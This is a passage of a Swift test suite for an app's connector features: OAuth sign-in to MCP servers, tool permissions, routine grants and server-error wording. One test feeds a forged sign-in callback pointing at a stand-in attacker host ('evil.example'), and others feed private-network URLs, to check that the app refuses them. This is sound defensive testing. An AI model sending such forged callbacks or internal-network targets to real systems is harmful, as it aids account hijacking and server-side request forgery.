        let payload = #"{"surfaceId":"mcp:docs:x","revision":1,"sourceComponentId":"go","actionName":"a","label":"Go","entered":[],"origin":{"connectorId":"c","connector":"Docs","tool":"t"}}"#
        var folder = TranscriptFolder()
        let action = try #require(folder.fold([AgentEventEnvelope(ordinal: 0, kind: "SurfaceActionReceived", payloadJson: payload)]).compactMap { item -> SurfaceActionItem? in
            if case .surfaceAction(let a) = item.body { return a }
            return nil
        }.first)
        #expect(action.origin?.connector == "Docs")
    }
}

// MARK: - the hand-off

/// A sign-in page that comes back with what the test says.
private struct ScriptedAuthenticator: WebAuthenticator {
    let answer: @Sendable (URL) throws -> URL
    let opened = Recorder<URL>()

    @MainActor func authenticate(url: URL, callbackScheme: String) async throws -> URL {
        opened.add(url)
        #expect(callbackScheme == "slopcoder")
        return try answer(url)
    }
}

@Suite @MainActor struct ConnectorOAuthFlowTests {
    let server = StubServer()

    private func flow(timeout: Duration = .seconds(30), verifier: String? = nil) -> ConnectorOAuthFlow {
        let seam = stubSeam(server)
        let make: @Sendable () -> String
        if let verifier { make = { verifier } } else { make = Pkce.makeVerifier }
        return ConnectorOAuthFlow(
            seam: { seam }, authenticator: StubWebAuthenticator(server: server), server: StubMode.credential.server,
            timeout: timeout, makeVerifier: make
        )
    }

    private func mcp(_ url: String) -> StartConnectorOAuthRequest {
        StartConnectorOAuthRequest(definitionKey: "mcp", channel: .web, mcpUrl: url)
    }

    @Test func signsInToAnMcpServerAndTheVerifierStaysInTheFlow() async throws {
        let flow = flow(verifier: fixtureVerifier)
        let ended = await flow.run(mcp("https://docs.example.com/mcp"))
        guard case .done(let id, let account) = ended else { Issue.record("\(ended)"); return }
        #expect(account == "@alice")
        let list = try await stubSeam(server).connectorList() ?? []
        #expect(list.contains { $0.id == id && $0.displayName == "docs.example.com" })

        let start = try #require(server.exchanges.first { $0.path.hasSuffix("connectors/oauth/start") })
        #expect(start.body?["channel"] == "app" && start.body?["appChallenge"] == .string(fixtureChallenge))
        #expect(server.exchanges.contains { $0.path == "connect/begin" })
        let complete = try #require(server.exchanges.first { $0.path.hasSuffix("connectors/oauth/complete") })
        #expect(complete.body?["appVerifier"] == "<redacted>")
        // Not in the record, the phase, or anything the model keeps.
        for exchange in server.exchanges { #expect(!"\(exchange)".contains(fixtureVerifier)) }
        #expect(!"\(flow.phase)".contains(fixtureVerifier))
        #expect(!String(reflecting: flow).contains(fixtureVerifier))
    }

    @Test func reconnectsAnExistingConnector() async throws {
        let list = try await stubSeam(server).connectorList() ?? []
        let gitlab = try #require(list.first { $0.id == gitlabId })
        let ended = await flow().run(ConnectorsModel.reconnectTarget(gitlab))
        #expect(ended == .done(connectorId: gitlabId, accountName: gitlab.accountName))
        let after = try await stubSeam(server).connectorList() ?? []
        #expect(after.first { $0.id == gitlabId }?.health.state == .ok)

        let forgejo = try #require(list.first { $0.id == forgejoId })
        guard case .failed(.accountMismatch?, _, let message) = await flow().run(ConnectorsModel.reconnectTarget(forgejo)) else {
            Issue.record("expected accountMismatch")
            return
        }
        #expect(message.contains("@bob"))
    }

    @Test func refusalsAtTheStartSayWhy() async {
        let cases: [(StartConnectorOAuthRequest, ConnectorOAuthError)] = [
            (StartConnectorOAuthRequest(definitionKey: "azure-devops"), .unsupported),
            (StartConnectorOAuthRequest(definitionKey: "forgejo", instance: "https://git.example.net"), .noClient),
            (mcp("http://10.0.0.5/mcp"), .invalidTarget),
            (mcp("https://open.example.com/mcp"), .signInNotRequired),
        ]
        for (target, code) in cases {
            let ended = await flow().run(target)
            guard case .failed(let error, let title, let message) = ended else { Issue.record("\(code): \(ended)"); continue }
            #expect(error == code && !title.isEmpty && !message.isEmpty)
        }
        // Nothing was opened for any of them.
        #expect(!server.exchanges.contains { $0.path == "connect/begin" })
    }

    @Test func aPrivateMcpUrlNeedsItsOptIn() async throws {
        let entry = ConnectorDirectoryEntry(key: "mcp", family: .mcp)
        let opted = ConnectorsModel.target(entry, mcpUrl: "http://10.0.0.5/mcp", allowPrivateNetwork: true)
        #expect(try encoded(opted)["allowPrivateNetwork"] == true)
        // Off is the server's default, so it isn't sent; nor is it sent without an MCP URL.
        #expect(try encoded(ConnectorsModel.target(entry, mcpUrl: "http://10.0.0.5/mcp"))["allowPrivateNetwork"] == false)
        // Only for an MCP URL.
        #expect(!StartConnectorOAuthRequest(definitionKey: "github", allowPrivateNetwork: true).allowPrivateNetwork)
        #expect(!ConnectorsModel.reconnectTarget(ConnectorSummary(id: docsId, definitionKey: "mcp")).allowPrivateNetwork)

        let ended = await flow().run(opted)
        #expect(ended != .failed(error: .invalidTarget, title: ConnectorWords.oAuthTitle(.invalidTarget), message: ""))
        guard case .done = ended else { Issue.record("\(ended)"); return }
        let start = try #require(server.exchanges.first { $0.path.hasSuffix("connectors/oauth/start") })
        #expect(start.body?["allowPrivateNetwork"] == true)
    }

    @Test func everyCodeThePageComesBackWithIsWorded() async {
        for code in [ConnectorOAuthError.denied, .providerError, .network, .ticketUsed, .stateMismatch] {
            let ended = await flow().run(mcp("https://\(code.rawValue).example.com/mcp"))
            guard case .failed(let error, _, let message) = ended else { Issue.record("\(code): \(ended)"); continue }
            #expect(error == code)
            // The server's sentence about it, from `oauth/{flowId}`.
            #expect(!message.isEmpty && message != ConnectorWords.oAuthWords(code))
        }
        #expect(!server.exchanges.contains { $0.path.hasSuffix("oauth/complete") })
    }

    @Test func refusalsAtTheEndSayWhy() async {
        for (word, code) in [("wronguser", ConnectorOAuthError.unknownFlow), ("expired", .expired)] {
            let ended = await flow().run(mcp("https://\(word).example.com/mcp"))
            guard case .failed(let error, _, _) = ended else { Issue.record("\(word): \(ended)"); continue }
            #expect(error == code)
        }
    }

    @Test func cancellingIsQuietAndTimingOutIsExpired() async {
        #expect(await flow().run(mcp("https://cancel.example.com/mcp")) == .cancelled)
        let slow = flow(timeout: .milliseconds(50))
        guard case .failed(.expired?, _, _) = await slow.run(mcp("https://slow.example.com/mcp")) else {
            Issue.record("expected a timeout")
            return
        }
        #expect(!server.exchanges.contains { $0.path.hasSuffix("oauth/complete") })
    }

    @Test func cancellingTheTaskClosesThePage() async {
        let flow = flow()
        let task = Task { await flow.run(mcp("https://slow.example.com/mcp")) }
        #expect(await settled { flow.phase == .browsing })
        task.cancel()
        #expect(await task.value == .cancelled)
        #expect(!flow.phase.isRunning)
    }

    /// Only the page's own return finishes a flow: no polling. A closed page leaves
    /// the flow unfinished even while the server says `awaitingApp`, and the same
    /// return URL through the app's general URL handler does nothing.
    @Test func onlyThePagesOwnReturnFinishesAFlow() async throws {
        let oauth = try connectorFixture("oauth")
        let started = oauth["startApp"].serialized()
        let awaiting = oauth["statusAwaitingApp"].serialized()
        let transport = RoutedTransport { request in
            request.url.hasSuffix("oauth/start") ? (200, started) : request.url.contains("oauth/0") ? (200, awaiting) : (404, "")
        }
        let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
        let page = ScriptedAuthenticator { _ in throw WebAuthenticationCancelled() }
        let flow = ConnectorOAuthFlow(seam: { seam }, authenticator: page, server: "https://slopcoder.example.com")
        #expect(await flow.run(mcp("https://docs.example.com/mcp")) == .cancelled)
        #expect(!transport.calls.contains { $0.url.hasSuffix("oauth/complete") })
        #expect(!transport.calls.contains { $0.method == "GET" && $0.url.contains("connectors/oauth/") })
        // The return arriving the other way, for the flow just started: not the app's business.
        let flowId = try #require(oauth["startApp"]["flowId"].string)
        let router = Router()
        #expect(!router.open(url: URL(string: "slopcoder://connectors/oauth?flow=\(flowId)")!))
        #expect(router.tab == .sessions && router.sessions.isEmpty && router.settings.isEmpty)
        #expect(!transport.calls.contains { $0.url.hasSuffix("oauth/complete") })
    }

    /// `noClient` now also means the sign-in app's issuer didn't match: the server's sentence wins.
    @Test func noClientSaysTheServersWords() {
        let issuer = "The sign-in app registered for that server answers for another issuer; ask your admin to register it again."
        #expect(ConnectorWords.oAuthMessage(.noClient, issuer) == issuer)
        #expect(ConnectorWords.oAuthMessage(.noClient, nil) == ConnectorWords.oAuthWords(.noClient))
        #expect(ConnectorWords.oAuthMessage(.noClient, "  ") == ConnectorWords.oAuthWords(.noClient))
    }

    /// The complete answers the stub can't reach from a real flow, read from the fixtures.
    @Test func completeAnswersFromTheFixtures() async throws {
        let oauth = try connectorFixture("oauth")
        for (key, code) in [("completeVerifierMismatch", ConnectorOAuthError.verifierMismatch), ("completeAlreadyCompleted", .alreadyCompleted),
                            ("completeUnknownFlow", .unknownFlow), ("completeAccountMismatch", .accountMismatch)] {
            let answer = oauth[key].serialized()
            let started = oauth["startApp"].serialized()
            let transport = RoutedTransport { request in
                request.url.hasSuffix("oauth/start") ? (200, started) : request.url.hasSuffix("oauth/complete") ? (200, answer) : (404, "")
            }
            let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
            let page = ScriptedAuthenticator { _ in URL(string: "slopcoder://connectors/oauth?flow=019ad100-0000-7000-8000-000000000061")! }
            let flow = ConnectorOAuthFlow(seam: { seam }, authenticator: page, server: "https://slopcoder.example.com", makeVerifier: { fixtureVerifier })
            let ended = await flow.run(mcp("https://docs.example.com/mcp"))
            guard case .failed(let error, _, let message) = ended else { Issue.record("\(key): \(ended)"); continue }
            #expect(error == code && message == oauth[key]["message"].string)
            let sent = try #require(transport.calls.last { $0.url.hasSuffix("oauth/complete") }?.body.flatMap { JSONValue.parse($0) })
            #expect(sent == withoutNulls(oauth["completeRequest"]))
            #expect(page.opened.values.first?.absoluteString == oauth["startApp"]["beginUrl"].string)
        }
    }

    @Test func aCallbackForAnotherFlowOrPlaceIsRefused() async throws {
        let started = try connectorFixture("oauth")["startApp"].serialized()
        let transport = RoutedTransport { request in request.url.hasSuffix("oauth/start") ? (200, started) : (404, "") }
        let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
        for (back, code) in [("slopcoder://connectors/oauth?flow=someone-else", ConnectorOAuthError?.some(.stateMismatch)),
                             ("slopcoder://settings/connectors", nil), ("https://evil.example/connectors/oauth?flow=x", nil)] {
            let page = ScriptedAuthenticator { _ in URL(string: back)! }
            let ended = await ConnectorOAuthFlow(seam: { seam }, authenticator: page, server: "https://slopcoder.example.com")
                .run(mcp("https://docs.example.com/mcp"))
            guard case .failed(let error, _, _) = ended else { Issue.record("\(back): \(ended)"); continue }
            #expect(error == code)
        }
        #expect(!transport.urls.contains { $0.hasSuffix("oauth/complete") })
    }

    @Test func readsTheReturnTarget() {
        #expect(ConnectorOAuthCallback.parse(URL(string: "slopcoder://connectors/oauth?flow=abc")!) == ConnectorOAuthCallback(flowId: "abc"))
        #expect(ConnectorOAuthCallback.parse(URL(string: "slopcoder://connectors/oauth?flow=abc&error=denied")!)?.error == .denied)
        #expect(ConnectorOAuthCallback.parse(URL(string: "slopcoder://connectors/oauth?error=denied")!) == nil)
        #expect(ConnectorOAuthCallback.parse(URL(string: "slopcoder://connectors/other?flow=abc")!) == nil)
        // The router leaves it alone: it belongs to the sign-in page, not to navigation.
        #expect(!Router().open(url: URL(string: "slopcoder://connectors/oauth?flow=abc")!))
    }

    /// An older server (404 on `oauth/start`) gets the old hint.
    @Test func anOlderServerGetsTheWebHint() async {
        let old = StubServer(connectors: false)
        let seam = stubSeam(old)
        let flow = ConnectorOAuthFlow(seam: { seam }, authenticator: StubWebAuthenticator(server: old), server: StubMode.credential.server)
        guard case .webOnly(let hint) = await flow.run(mcp("https://docs.example.com/mcp")) else {
            Issue.record("expected the web hint")
            return
        }
        #expect(hint.contains("stub.invalid/settings/connectors"))
    }
}

// MARK: - models against the stub

@Suite @MainActor struct ConnectorModelTests {
    let server = StubServer()
    var seam: Seam { stubSeam(server) }

    @Test func thePageReadsAndFallsBackOnAnOlderServer() async throws {
        let seam = seam
        let model = ConnectorsModel(seam: { seam })
        await model.load()
        #expect(model.support == .connectors && model.connectors.count == 10 && model.directory.count == 12 + StubConnectorBook.publishedStandIns.count)
        #expect(model.attention.count >= 4 && model.groups.count == 3)

        let old = stubSeam(StubServer(connectors: false))
        let fallback = ConnectorsModel(seam: { old })
        await fallback.load()
        #expect(fallback.support == .legacy && fallback.connectors.isEmpty)
        // Its old routes still answer.
        #expect(try await old.gitConnections().count == 3)
        #expect(try await old.sessionConnectors(StubWorld.idleId) == nil)
        #expect(try await old.checkConnectorGrants([]) == nil)
    }

    @Test func addingWithATokenAndARefusal() async throws {
        let seam = seam
        let model = ConnectorsModel(seam: { seam })
        await model.load()
        let refused = await model.create(CreateConnectorRequest(definitionKey: "github", token: "refused-token"))
        #expect(refused.error == "That token was refused by code.example.org (401).")
        let made = await model.create(CreateConnectorRequest(definitionKey: "git", instance: "https://code.example.org/team/", token: "t", username: "deploy"))
        #expect(made.error == nil && made.id != nil && model.connectors.count == 11 && model.notice == "Connected.")
        // The token never reached the record.
        #expect(!server.exchanges.contains { "\($0)".contains("refused-token") })
        // An MCP server that wants sign-in says so rather than being added.
        let mcp = await model.create(CreateConnectorRequest(definitionKey: "mcp", mcp: McpConnectorDraft(transport: .http, url: "https://docs.example.com/mcp")))
        #expect(mcp.signInRequired && model.connectors.count == 11)
        let secret = await model.create(CreateConnectorRequest(definitionKey: "mcp", mcp: McpConnectorDraft(
            transport: .http, url: "https://open.example.com/mcp", secrets: ["API_KEY": "mcp-secret-value"]
        )))
        #expect(secret.id != nil)
        #expect(!server.exchanges.contains { "\($0)".contains("mcp-secret-value") })
    }

    @Test func availableToSessionsAndDisconnect() async {
        let seam = seam
        let model = ConnectorsModel(seam: { seam })
        await model.load()
        await model.setEnabled(docsId, false)
        #expect(model.connector(docsId)?.enabled == false && model.connector(docsId)?.health.state == .off)
        #expect(await model.disconnect(docsId))
        #expect(model.connector(docsId) == nil)
    }

    @Test func toolsPermissionsKindsAndPresets() async throws {
        let seam = seam
        let model = ConnectorDetailModel(connectorId: docsId, seam: { seam })
        await model.load()
        #expect(model.tools.count == 11 && model.summary?.attention.contains { $0.kind == .newTools } == true)
        let search = try #require(model.tools.first { $0.name == "search_docs" })
        await model.setPermission(search, .ask)
        #expect(model.tools.first { $0.name == "search_docs" }?.behaviour == .asksEveryTime)
        let sent = try #require(server.exchanges.last { $0.method == "PATCH" })
        #expect(sent.path.hasSuffix("tools/search_docs") && sent.body == ["permission": "ask"])

        let create = try #require(model.tools.first { $0.name == "create_page" })
        await model.setKind(create, .read)
        #expect(model.tools.first { $0.name == "create_page" }.map(ConnectorWords.kindLabel) == "Reads (you confirmed)")
        await model.setKind(try #require(model.tools.first { $0.name == "create_page" }), .server)
        #expect(model.tools.first { $0.name == "create_page" }?.kindSource == .server)

        // Deciding about the new tool answers "new tools".
        await model.setPermission(try #require(model.tools.first { $0.name == "summarize_page" }), .allow)
        #expect(model.summary?.attention.contains { $0.kind == .newTools } == false)

        await model.applyPreset(.readOnly)
        #expect(model.tools.filter { !$0.removed && $0.kind == .write }.allSatisfy { $0.permission == .never })
        #expect(model.notice == "Read only applied.")
        // A removed tool can't be changed: nothing is sent.
        let before = server.exchanges.count
        await model.setPermission(try #require(model.tools.first { $0.name == "legacy_sync" }), .allow)
        #expect(server.exchanges.count == before)
    }

    @Test func renameTestPairAndSwitches() async throws {
        let seam = seam
        let docs = ConnectorDetailModel(connectorId: docsId, seam: { seam })
        await docs.load()
        #expect(await docs.rename("Team docs") && docs.summary?.displayName == "Team docs")
        #expect(!(await docs.rename("  ")))
        await docs.test()
        #expect(docs.tested?.toolCount == 10)
        await docs.setShowSurfaces(false)
        #expect(docs.detail?.settings.mcp?.showSurfaces == false)
        await docs.setOnByDefault(false)
        #expect(docs.summary?.onByDefault == false)

        let telegram = ConnectorDetailModel(connectorId: telegramId, seam: { seam })
        await telegram.load()
        #expect(!(await telegram.pair("000000")) && telegram.error == "That code is not pending on this bot.")
        let code = try #require(telegram.detail?.settings.channel?.pendingPairings.first?.code)
        #expect(await telegram.pair(code) && telegram.notice == "Paired.")
        let peer = try #require(telegram.detail?.settings.channel?.pairedPeers.first)
        await telegram.unpair(peer)
        #expect(telegram.detail?.settings.channel?.pairedPeers.contains(peer) == false)

        #expect(await docs.disconnect() && docs.gone)
        await docs.load()
        #expect(docs.gone)
    }

    @Test func aSessionsSwitchesPendingToolsAndRefresh() async throws {
        let seam = seam
        let model = SessionConnectorsModel(sessionId: StubWorld.idleId, seam: { seam })
        await model.load()
        #expect(model.shown && model.rows.count == 3 && model.warning == nil && model.needsRefresh)
        await model.setOn("019ad100-0000-7000-8000-000000000009", true)
        #expect(model.row("019ad100-0000-7000-8000-000000000009")?.on == true)
        await model.setTool(docsId, tool: "old_lookup", on: true)
        #expect(model.row(docsId)?.toolsOff == ["purge_space"] && model.row(docsId)?.toolsPending.contains("old_lookup") == true)
        let sent = try #require(server.exchanges.last { $0.method == "PATCH" })
        #expect(sent.body == ["toolsOff": ["purge_space"]])
        await model.allToolsOn(docsId)
        #expect(server.exchanges.last { $0.method == "PATCH" }?.body == ["toolsOff": []])
        await model.loadTools(docsId)
        #expect(model.tools[docsId]?.contains { $0.name == "legacy_sync" } == false)

        await model.refreshTools()
        #expect(server.exchanges.contains { $0.path.hasSuffix("/slash/") && $0.body?["input"] == "/refresh" })
        #expect(!model.needsRefresh)

        let running = SessionConnectorsModel(sessionId: StubWorld.runningId, seam: { seam })
        await running.load()
        #expect(running.state?.legacy == true && running.warning != nil)

        let old = stubSeam(StubServer(connectors: false))
        let hidden = SessionConnectorsModel(sessionId: StubWorld.idleId, seam: { old })
        await hidden.load()
        #expect(!hidden.shown)
    }

    @Test func aChannelHasNoSessionSwitch() {
        let state = SessionConnectors(connectors: [
            SessionConnector(connectorId: "a", on: true),
            SessionConnector(connectorId: "b", on: true, sessionSwitch: .none),
            SessionConnector(connectorId: "c", on: true, sessionSwitch: ConnectorSessionSwitch(rawValue: "someday")),
        ])
        #expect(state.connectors.filter { $0.sessionSwitch.offersSwitch }.map(\.connectorId) == ["a"])
    }

    @Test func theStubsCheckIsTheFixtures() throws {
        let routine = try connectorFixture("routine")
        let book = StubConnectorBook(routineId: StubWorld.routineId, sessionId: StubWorld.idleId, runningSessionId: StubWorld.runningId)
        let grants = routine["grants"].arrayValue.compactMap { $0.decoded(RoutineConnectorGrant.self) }
        #expect(book.check(grants) == routine["check"].decoded(RoutineConnectorCheck.self))
        // The server's `ConnectorTurnPolicy.ForgeTools`, which detail-git.json lists.
        let listed = try connectorFixture("detail-git")["detail"]["tools"].arrayValue.compactMap { $0["name"].string }
        #expect(StubConnectorBook.forgeToolNames == listed)
    }
}

// MARK: - the routine editor

@Suite @MainActor struct RoutineGrantTests {
    let server = StubServer()

    private func editor(_ server: StubServer) -> RoutineEditorModel {
        let seam = stubSeam(server)
        return RoutineEditorModel(routineId: StubWorld.routineId, seam: { seam }, router: Router())
    }

    private func lastSave(_ server: StubServer) throws -> JSONValue {
        try #require(server.exchanges.last { $0.method == "PUT" && $0.path.contains("automations") }?.body)
    }

    @Test func unchangedGrantsAreNotSent() async throws {
        let model = editor(server)
        _ = await model.load()
        #expect(model.grantsSupported && model.grants.count == 2)
        #expect(model.grant(docsId)?.grantedBy == .agent)
        #expect(model.grantCheck?.ready == false && model.grantBlock == nil)
        #expect(!model.grantable.contains { $0.family == .channel && $0.sessionSwitch == .none })
        model.setName("morning-digest")
        #expect(await model.save(thenRun: false) == .done)
        #expect(try lastSave(server)["connectorGrants"] == .null)
    }

    @Test func undecidedToolsBlockSavingInTheServersWords() async throws {
        let model = editor(server)
        _ = await model.load()
        await model.decide(docsId, tool: "export_space", .allow)
        let both = "4 tools of Docs are undecided. 13 tools of GitLab are undecided."
        #expect(model.grantsChanged && model.grantBlock == both)
        #expect(model.undecided(docsId) == ["old_lookup", "update_page", "purge_space", "summarize_page"])
        #expect(await model.save(thenRun: false) == nil)
        #expect(model.error == both)
        #expect(!server.exchanges.contains { $0.method == "PUT" })

        await model.decideRest(docsId)
        #expect(model.grant(docsId)?.tools["summarize_page"] == .allow && model.grant(docsId)?.tools["purge_space"] == .never)
        // GitLab needs signing in again, which doesn't block saving; its 13 undecided
        // forge tools do (the check lists them whatever its health), and can be decided
        // here though its detail isn't loaded.
        #expect(model.grantBlock == "13 tools of GitLab are undecided.")
        #expect(Set(model.undecided(gitlabId)) == Set(StubConnectorBook.forgeToolNames).subtracting(["list_pull_requests", "create_issue"]))
        #expect(await model.save(thenRun: false) == nil)
        await model.decideRest(gitlabId)
        // Reads allowed, the rest not.
        #expect(model.grant(gitlabId)?.tools["get_issue"] == .allow && model.grant(gitlabId)?.tools["update_issue"] == .never)
        #expect(model.grant(gitlabId)?.tools["list_pull_requests"] == .allow)
        #expect(model.grantBlock == nil && model.grantCheck?.connectors.first { $0.connectorId == gitlabId }?.problem == "GitLab needs reconnecting.")
        #expect(await model.save(thenRun: false) == .done)
        let sent = try lastSave(server)["connectorGrants"].arrayValue
        #expect(sent.count == 2 && sent[0]["tools"]["export_space"] == "allow")
        #expect(!model.grantsChanged && model.grants.allSatisfy { !$0.needsReview && $0.grantedBy == .person })
        // As the server keeps them.
        let kept = try #require(try await stubSeam(server).routineConnectorCheck(StubWorld.routineId))
        #expect(kept.connectors.allSatisfy { !$0.needsReview })
    }

    @Test func addingAndRemovingGrants() async throws {
        let model = editor(server)
        _ = await model.load()
        let github = try #require(model.ungranted.first { $0.id == githubId })
        await model.addGrant(github.id)
        // Its detail lists the 15 forge tools the check names, each with its kind.
        #expect(model.grantTools[githubId]?.count == 15 && model.undecided(githubId).count == 15)
        #expect(model.grantToolList(githubId).map(\.name) == model.grantTools[githubId]?.map(\.name))
        #expect(model.grantBlock?.contains("GitHub") == true)
        await model.removeGrant(githubId)
        await model.removeGrant(docsId)
        await model.decideRest(gitlabId)
        #expect(model.grantBlock == nil)
        #expect(await model.save(thenRun: false) == .done)
        #expect(try lastSave(server)["connectorGrants"].arrayValue.count == 1)
        // Removing them all is an empty list, not "unchanged".
        await model.removeGrant(gitlabId)
        #expect(await model.save(thenRun: false) == .done)
        #expect(try lastSave(server)["connectorGrants"] == .array([]))
    }

    @Test func anOlderServerHasNoGrants() async throws {
        let old = StubServer(connectors: false)
        let model = editor(old)
        _ = await model.load()
        #expect(!model.grantsSupported && model.grants.isEmpty && model.grantCheck == nil)
        await model.addGrant(docsId)
        #expect(model.grants.isEmpty)
        model.setName("morning-digest")
        #expect(await model.save(thenRun: false) == .done)
        #expect(try lastSave(old)["connectorGrants"] == .null)
    }
}

// MARK: - the stub says what the server says

/// Sentences and orderings from `ServerConnectorsApi`, `ConnectorToolCatalog` and
/// `ConnectorOAuthFlows`, so the stub refuses what the server refuses, in its words.
@Suite struct StubSaysWhatTheServerSaysTests {
    let server = StubServer()
    private var seam: Seam { stubSeam(server) }

    @Test func writesAreRefusedInTheServersWords() async throws {
        // GitLab signs in through a browser.
        #expect(try await seam.updateConnector(gitlabId, UpdateConnectorRequest(token: "glpat-x"))
            == "This connector signs in through a browser; reconnect it instead of pasting a token.")
        #expect(try await seam.updateConnector(gitlabId, UpdateConnectorRequest(appPassword: "x"))
            == "Only a Tangled connector signs in with an app password.")
        #expect(try await seam.updateConnector(gitlabId, UpdateConnectorRequest(mcp: McpConnectorDraft(url: "https://x.example")))
            == "Those settings belong to another kind of connector.")
        // Only ntfy works without its secret.
        #expect(try await seam.updateConnector(telegramId, UpdateConnectorRequest(channel: ChannelConnectorDraft(clearSecret: true)))
            == "A Telegram channel needs its secret; replace it instead.")
        #expect(try await seam.updateConnector(ntfyId, UpdateConnectorRequest(channel: ChannelConnectorDraft(clearSecret: true))) == nil)
        // A signed-in MCP connector stays on its URL.
        #expect(try await seam.updateConnector(docsId, UpdateConnectorRequest(mcp: McpConnectorDraft(url: "https://elsewhere.example/mcp")))
            == "This connector is signed in to its server; add a new connector for another URL.")
        #expect(try await seam.updateConnector(docsId, UpdateConnectorRequest(displayName: "GitHub")) == nil)
        #expect(try await seam.updateConnector(gitlabId, UpdateConnectorRequest(displayName: "GitHub"))
            == "You already have a connector named \"GitHub\".")
        #expect(try await seam.updateConnector(gitlabId, UpdateConnectorRequest(displayName: "  ")) == "Give it a name.")
        #expect(try await seam.patchConnector(gitlabId, PatchConnectorRequest(showSurfaces: true))
            == "Only an MCP connector shows interactive results.")
    }

    @Test func toolsAndPresetsAreRefusedInTheServersWords() async throws {
        #expect(try await seam.applyConnectorPreset(gitlabId, .readOnly) == "Presets apply to an MCP connector's tools.")
        #expect(try await seam.updateConnectorTool(gitlabId, tool: "get_issue", UpdateConnectorToolRequest(kind: .read))
            == "A built-in tool's kind is slopcoder's own and cannot be changed.")
        #expect(try await seam.updateConnectorTool(gitlabId, tool: "get_issue", UpdateConnectorToolRequest(permission: .ask)) == nil)
        #expect(try await seam.updateConnectorTool(gitlabId, tool: "nope", UpdateConnectorToolRequest(permission: .ask))
            == "GitLab has no tool 'nope'.")
        #expect(try await seam.updateConnectorTool(docsId, tool: "nope", UpdateConnectorToolRequest(permission: .ask))
            == "Docs has not listed a tool 'nope'.")
        #expect(try await seam.updateConnectorTool(telegramId, tool: "x", UpdateConnectorToolRequest(permission: .ask)) == "A channel has no tools.")
        #expect(try await seam.updateSessionConnector(StubWorld.runningId, connector: telegramId, UpdateSessionConnectorRequest(on: true))
            == "A channel puts nothing in a session, so it has no switch.")
    }

    @Test func newBadgesClearOnlyWhenAToolChanges() async throws {
        #expect(try #require(try await seam.connector(docsId)).tools.contains { $0.new })
        // Reading isn't reviewing.
        #expect(try #require(try await seam.connector(docsId)).tools.contains { $0.new })
        let some = try #require(try await seam.connector(docsId)?.tools.first { !$0.removed })
        #expect(try await seam.updateConnectorTool(docsId, tool: some.name, UpdateConnectorToolRequest(permission: .ask)) == nil)
        #expect(try #require(try await seam.connector(docsId)).tools.allSatisfy { !$0.new })
    }

    @Test func aSignInIsCheckedInTheServersOrder() async throws {
        let noChallenge = try #require(try await seam.startConnectorOAuth(StartConnectorOAuthRequest(definitionKey: "azure-devops")))
        // The challenge is checked before the target.
        #expect(noChallenge.error == .invalidTarget && noChallenge.message == "The app's challenge must be the base64url SHA-256 of its verifier.")
        let challenge = Pkce.challenge(for: "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk")
        let channel = try #require(try await seam.startConnectorOAuth(StartConnectorOAuthRequest(
            definitionKey: "telegram", connectorId: telegramId, appChallenge: challenge
        )))
        #expect(channel.error == .invalidTarget && channel.message == "There is no such connector to reconnect.")
        let privately = try #require(try await seam.startConnectorOAuth(StartConnectorOAuthRequest(
            definitionKey: "mcp", mcpUrl: "http://10.0.0.5/mcp", appChallenge: challenge
        )))
        // The server's sentence, as oauth.json records it.
        let recorded = try connectorFixture("oauth")["startInvalidTarget"]["message"].string
        #expect(privately.error == .invalidTarget && privately.message == recorded)

        // Not back from the provider yet: the verifier is right, the flow isn't finished.
        let started = try #require(try await seam.startConnectorOAuth(StartConnectorOAuthRequest(
            definitionKey: "mcp", mcpUrl: "https://docs.example.com/mcp", appChallenge: challenge
        )))
        let early = try await seam.completeConnectorOAuth(CompleteConnectorOAuthRequest(
            flowId: try #require(started.flowId), appVerifier: "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"
        ))
        #expect(early.error == .unknownFlow && early.message == "This sign-in hasn't come back from the provider yet.")
    }
}

// MARK: - published connectors

@Suite @MainActor struct PublishedConnectorTests {
    private func entry(_ methods: [ConnectorSignInMethodKind], published: Bool = true) -> ConnectorDirectoryEntry {
        ConnectorDirectoryEntry(
            key: "mcp", family: .mcp, signIn: ConnectorSignIn(methods: methods.map { ConnectorSignInMethod(method: $0) }),
            publishedId: published ? "p" : nil
        )
    }

    @Test func theProbesAnswerChoosesTheWayIn() {
        #expect(ConnectorWords.publishedConnect(entry([.oAuth])) == .signIn)
        #expect(ConnectorWords.publishedConnect(entry([.mcpUrl])) == .connect)
        #expect(ConnectorWords.publishedConnect(entry([.mcpUrl, .oAuth])) == .connectThenSignIn)
        #expect(ConnectorWords.publishedConnect(entry([.mcpUrl], published: false)) == nil)
        #expect(ConnectorWords.publishedTitle(.signIn) == "Sign in" && ConnectorWords.publishedTitle(.connectThenSignIn) == "Connect")
    }

    @Test func connectingSendsOnlyThePublishedIdAndIsListedAtOnce() async throws {
        let server = StubServer()
        let seam = stubSeam(server)
        let model = ConnectorsModel(seam: { seam })
        await model.load()
        let wiki = try #require(model.directory.first { $0.label == "Team wiki" })
        #expect(ConnectorWords.publishedConnect(wiki) == .connect)
        let made = await model.connectPublished(wiki)
        let id = try #require(made.id)
        let sent = try #require(server.exchanges.last { $0.method == "POST" && $0.path.hasSuffix("api/seam/connectors") }?.body)
        #expect(sent == ["definitionKey": "mcp", "publishedId": .string(try #require(wiki.publishedId))])
        // Listed as soon as it's added.
        let detail = try #require(try await seam.connector(id))
        #expect(!detail.tools.isEmpty && detail.connector.displayName == "Team wiki")

        // One that didn't answer: Connect asks for sign-in, which starts with the same publishedId.
        let board = try #require(model.directory.first { $0.label == "Status board" })
        #expect(ConnectorWords.publishedConnect(board) == .connectThenSignIn)
        #expect(await model.connectPublished(board).signInRequired)
        let target = ConnectorsModel.target(board)
        #expect(target.publishedId == board.publishedId && target.mcpUrl == nil)
    }
}

// MARK: - a connector surface's text

@Suite struct ConnectorMarkdownTests {
    private func plain(_ text: String) -> String {
        ConnectorMarkdown.parse(text).map { block -> String in
            if case .paragraph(let inlines) = block { return Markdown.plainText(inlines) }
            return ""
        }.joined(separator: "\n")
    }

    private func links(_ blocks: [MarkdownBlock]) -> [String] {
        func walk(_ inlines: [MarkdownInline]) -> [String] {
            inlines.flatMap { inline -> [String] in
                switch inline {
                case .link(let href, let children): return [href] + walk(children)
                case .strong(let c), .emphasis(let c), .strike(let c): return walk(c)
                default: return []
                }
            }
        }
